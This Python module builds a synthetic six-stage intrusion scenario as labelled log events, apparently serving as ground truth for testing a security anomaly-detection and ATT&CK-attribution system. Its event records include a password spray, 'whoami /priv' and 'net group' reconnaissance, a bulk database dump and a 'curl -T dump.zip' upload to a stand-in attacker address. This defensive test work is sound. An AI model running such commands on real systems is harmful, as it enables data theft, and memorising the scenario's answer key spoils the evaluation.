"""Operation SILENT VAULT — scripted 6-stage APT replay (docs/DATA.md §2).

Deterministic, fixed-timestamp stages injected on the attack day (2026-01-12, the
day after the 7 clean days). Two variants share the same TTPs:
  - silent_vault   (A): victim u_priya_hr
  - silent_vault_b (B): shifted timing + second victim u_ops_03

Injection labels are the ground truth for anomaly precision/recall AND attribution
accuracy in eval/. T-IDs are VERIFIED against the ingested ATT&CK corpus in P3 and
corrected there via ground_truth() if any is absent.
"""
from __future__ import annotations

from datetime import datetime, timedelta, timezone

from data.synthetic import SyntheticLogGenerator, SYNTHETIC_IDENTITIES

ATTACK_DAY = datetime(2026, 1, 12, tzinfo=timezone.utc)   # CORPUS_START + 7 days (a Monday)
ATTACK_START_DAY = 7

# Spray targets — HR-department users (u_priya_hr is the one that succeeds).
SPRAY_USERS = ["u_hr_a", "u_hr_b", "u_priya_hr", "u_hr_c", "u_hr_d"]


def _iso(dt: datetime) -> str:
    return dt.astimezone(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")


def _stage_defs(victim: str, hour_shift: int) -> list[dict]:
    """Six stages with fixed offsets from ATTACK_DAY. hour_shift lets variant B move timing."""
    base = ATTACK_DAY + timedelta(hours=2 + hour_shift)   # off-hours start ~02:00
    return [
        {"stage": 1, "ts": _iso(base + timedelta(minutes=0)),
         "identity": victim, "expected_ttps": ["T1110"], "action": "password_spray"},
        {"stage": 2, "ts": _iso(base + timedelta(minutes=12)),
         "identity": victim, "expected_ttps": ["T1078"], "action": "auth_success"},
        {"stage": 3, "ts": _iso(base + timedelta(minutes=20)),
         "identity": victim, "expected_ttps": ["T1078.004"], "action": "privilege_use_new_device"},
        {"stage": 4, "ts": _iso(base + timedelta(minutes=35)),
         "identity": "svc_backup", "expected_ttps": ["T1021"], "action": "lateral_movement"},
        {"stage": 5, "ts": _iso(base + timedelta(minutes=48)),
         "identity": "svc_backup", "expected_ttps": ["T1005"], "action": "sensitive_data_access"},
        {"stage": 6, "ts": _iso(base + timedelta(minutes=62)),
         "identity": "svc_backup", "expected_ttps": ["T1041"], "action": "staged_exfil"},
    ]


def _events_for_stage(stage: dict) -> list[dict]:
    """Materialise the malicious events for one stage (labelled)."""
    victim = stage["identity"]
    action = stage["action"]
    ts0 = datetime.strptime(stage["ts"], "%Y-%m-%dT%H:%M:%SZ").replace(tzinfo=timezone.utc)
    attacker_ip = "203.0.113.66"   # external (TEST-NET-3) — clearly not an internal 10.x home subnet
    common = {"stage": stage["stage"], "expected_ttps": stage["expected_ttps"], "label": "malicious"}
    ev: list[dict] = []

    if action == "password_spray":
        for i, target in enumerate(SPRAY_USERS):
            ev.append({**common, "ts": _iso(ts0 + timedelta(seconds=i * 30)),
                       "identity_id": target, "device_id": "unknown_ext",
                       "event_type": "auth", "src_ip": attacker_ip, "dst_asset": "AD_DC01",
                       "bytes_in": 2000, "bytes_out": 1000, "process": "kerberos",
                       "command": "logon attempt", "success": target == SPRAY_USERS[2]})
    elif action == "auth_success":
        ev.append({**common, "ts": stage["ts"], "identity_id": victim, "device_id": "unknown_ext",
                   "event_type": "auth", "src_ip": attacker_ip, "dst_asset": "AD_DC01",
                   "bytes_in": 5000, "bytes_out": 2000, "process": "kerberos",
                   "command": "logon success", "success": True})
    elif action == "privilege_use_new_device":
        ev.append({**common, "ts": stage["ts"], "identity_id": victim, "device_id": "dev_attacker_new",
                   "event_type": "process", "src_ip": attacker_ip, "dst_asset": "AD_DC01",
                   "bytes_in": 3_000_000, "bytes_out": 1_000_000, "process": "powershell.exe",
                   "command": "whoami /priv; net group 'Domain Admins'", "success": True})
    elif action == "lateral_movement":
        ev.append({**common, "ts": stage["ts"], "identity_id": victim, "device_id": "dev_attacker_new",
                   "event_type": "access", "src_ip": attacker_ip, "dst_asset": "svc_backup",
                   "bytes_in": 4_000_000, "bytes_out": 2_000_000, "process": "psexec.exe",
                   "command": "connect svc_backup; enum shares", "success": True})
    elif action == "sensitive_data_access":
        ev.append({**common, "ts": stage["ts"], "identity_id": victim, "device_id": "dev_attacker_new",
                   "event_type": "access", "src_ip": attacker_ip, "dst_asset": "EXAM_DB",
                   "bytes_in": 20_000_000, "bytes_out": 3_000_000, "process": "sqlcmd.exe",
                   "command": "SELECT * FROM exam_results", "success": True})
    elif action == "staged_exfil":
        ev.append({**common, "ts": stage["ts"], "identity_id": victim, "device_id": "dev_attacker_new",
                   "event_type": "access", "src_ip": attacker_ip, "dst_asset": "EXAM_DB",
                   "bytes_in": 5_000_000, "bytes_out": 800_000_000, "process": "curl.exe",
                   "command": "curl -T dump.zip https://203.0.113.66/upload", "success": True})
    return ev


def _inject(baseline_logs: list[dict], victim: str, hour_shift: int) -> list[dict]:
    """Attack-day background (1 day) + the 6 malicious stages, sorted by ts."""
    gen = SyntheticLogGenerator()
    background: list[dict] = []
    for ident in SYNTHETIC_IDENTITIES:
        background.extend(gen.generate_baseline_logs(
            ident["identity_id"], days=1, start_day=ATTACK_START_DAY))
    malicious: list[dict] = []
    for st in _stage_defs(victim, hour_shift):
        malicious.extend(_events_for_stage(st))
    day = background + malicious
    day.sort(key=lambda e: (e["ts"], e.get("identity_id", "")))
    return day


def inject_silent_vault(baseline_logs: list[dict]) -> list[dict]:
    """Variant A — victim u_priya_hr."""
    return _inject(baseline_logs, victim="u_priya_hr", hour_shift=0)


def inject_silent_vault_b(baseline_logs: list[dict]) -> list[dict]:
    """Variant B — shifted timing + second victim u_ops_03 (for the EVOLVE A/B beat)."""
    return _inject(baseline_logs, victim="u_ops_03", hour_shift=3)


def ground_truth(name: str = "silent_vault") -> dict:
    """{stage: {ts, identity, expected_ttps}} — consumed by eval/ and the round-trip gate."""
    if name == "silent_vault":
        stages = _stage_defs("u_priya_hr", 0)
    elif name == "silent_vault_b":
        stages = _stage_defs("u_ops_03", 3)
    else:
        raise ValueError(f"unknown scenario {name}")
    return {st["stage"]: {"ts": st["ts"], "identity": st["identity"],
                          "expected_ttps": st["expected_ttps"]} for st in stages}


SCENARIOS = {"silent_vault": inject_silent_vault, "silent_vault_b": inject_silent_vault_b}


def load(name: str = "silent_vault") -> list[dict]:
    """Deterministic attack-day event stream (background + 6 malicious stages) for a scenario."""
    if name not in SCENARIOS:
        raise ValueError(f"unknown scenario {name}")
    return SCENARIOS[name]([])
